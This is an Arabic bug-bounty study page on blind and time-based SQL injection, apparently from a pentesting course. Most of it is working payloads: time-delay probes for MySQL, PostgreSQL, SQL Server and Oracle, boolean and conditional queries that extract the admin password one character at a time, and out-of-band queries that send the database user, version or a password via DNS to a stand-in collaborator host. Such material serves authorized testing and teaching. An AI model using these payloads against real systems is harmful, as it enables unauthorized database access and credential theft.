> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# ⏱️ الحقن الأعمى والزمني (Blind & Time-Based SQLi)

> **المرحلة**: 07.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $2,000 - $7,000

---

## ⚡ فحص الحقن الزمني (Time Delay Payloads)
إذا كان التطبيق لا يظهر أي أخطاء أو نصوص، أجبر قاعدة البيانات على النوم لمدة 10 ثوانٍ:

- **MySQL**:
  `' OR (SELECT 1 FROM (SELECT SLEEP(10))A)-- -`
- **PostgreSQL**:
  `' || pg_sleep(10)--`
- **Microsoft SQL Server**:
  `'; WAITFOR DELAY '0:0:10'--`
- **Oracle**:
  `' AND 1=dbms_pipe.receive_message('RDS',10)--`

إذا استغرق الطلب في Burp Repeater أكثر من 10 ثوانٍ ليعود، فهذا دليل قاطع لا يقبل الشك على وجود حقن أعمى!


---

## 🔍 1. الاستطلاع الموجه: أين تجد Blind SQLi؟

تظهر ثغرات **Blind SQLi** غالباً في الأماكن التي لا تطبع نتائج من قاعدة البيانات على الشاشة، مثل:
1. **الكوكيز والترويسات (Cookies & HTTP Headers)**:
   - كوكيز التتبع مثل `Cookie: TrackingId=xyz123`.
   - ترويسات الإحصائيات والتسجيل (Logging): `User-Agent`, `Referer`, `X-Forwarded-For` (حيث يحفظها السيرفر داخل جدول الزيارات عبر استعلام `INSERT INTO logs`).
2. **معاملات الفلترة والـ Checkboxes وتحديث الحالة**:
   - طلبات ترجع فقط `{"status": "ok"}` أو `200 OK` مقابل `404 Not Found`.

---

## 💥 2. كيفية الاستغلال خطوة بخطوة (Boolean-Based & Time-Based)

### السيناريو 1: الحقن المنطقي الأعمى (Boolean-Based Blind SQLi)
عندما يتغير محتوى الصفحة (تختفي كلمة "Welcome" أو يتغير حجم الرد `Content-Length`) بين الشرط الصحيح والشرط الخاطئ:

```http
# شرط صحيح (يرجع الصفحة كاملة أو 200 OK)
GET /items?id=10' AND '1'='1 HTTP/1.1

# شرط خاطئ (تختفي النتائج أو يرجع 404)
GET /items?id=10' AND '1'='2 HTTP/1.1
```

#### استخراج البيانات حرفاً بحرف عبر الشرط المنطقي:
```sql
-- فحص هل أول حرف من اسم قاعدة البيانات هو 'a'؟
' AND SUBSTRING((SELECT database()), 1, 1) = 'a'-- -

-- فحص هل أول حرف من كلمة سر admin أكبر من 'm'؟ (طريقة البحث الثنائي السريعة)
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'), 1, 1)) > 109-- -
```

---

### السيناريو 2: الحقن الزمني المشروط (Conditional Time-Based SQLi)
عندما لا يتغير أي حرف في رد السيرفر أبداً، نجعل السيرفر **ينام 10 ثوانٍ فقط إذا كان الحرف صحيحاً**:

```sql
-- 1. MySQL: نم 10 ثوانٍ إذا كان أول حرف من المستخدم هو 'r' (root)
' AND IF(SUBSTRING(user(),1,1)='r', SLEEP(10), 0)-- -

-- 2. PostgreSQL: نم 10 ثوانٍ إذا كان طول كلمة سر المسؤول أكبر من 5
'; SELECT CASE WHEN (LENGTH((SELECT password FROM users WHERE username='admin')) > 5) THEN pg_sleep(10) ELSE pg_sleep(0) END--

-- 3. Microsoft SQL Server:
'; IF (SUBSTRING((SELECT system_user),1,1) = 's') WAITFOR DELAY '0:0:10'--
```

---

## 🛠️ 3. الحقن خارج النطاق (Out-of-Band OOB SQLi via DNS)

بدلاً من الانتظار لساعات في استخراج البيانات حرفاً بحرف عبر `SLEEP`، يمكنك إجبار قاعدة البيانات على إرسال الكلمة السرية كاملة في طلب DNS واحد إلى **Burp Collaborator**!

```sql
-- 1. Oracle (XXE / UTL_HTTP / DBMS_LDAP)
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT user FROM dual)||'.YOUR-COLLABORATOR.oastify.com/"> %remote;]>'),'/l') FROM dual--

-- 2. Microsoft SQL Server (xp_dirtree)
'; DECLARE @p varchar(1024); SET @p=(SELECT @@version); EXEC('master..xp_dirtree "//'+@p+'.YOUR-COLLABORATOR.oastify.com/a"');--

-- 3. MySQL (على نظام Windows فقط إذا كانت secure_file_priv فارغة)
' UNION SELECT LOAD_FILE(CONCAT('\\\\', (SELECT password FROM users LIMIT 1), '.YOUR-COLLABORATOR.oastify.com\\a'))-- -
```
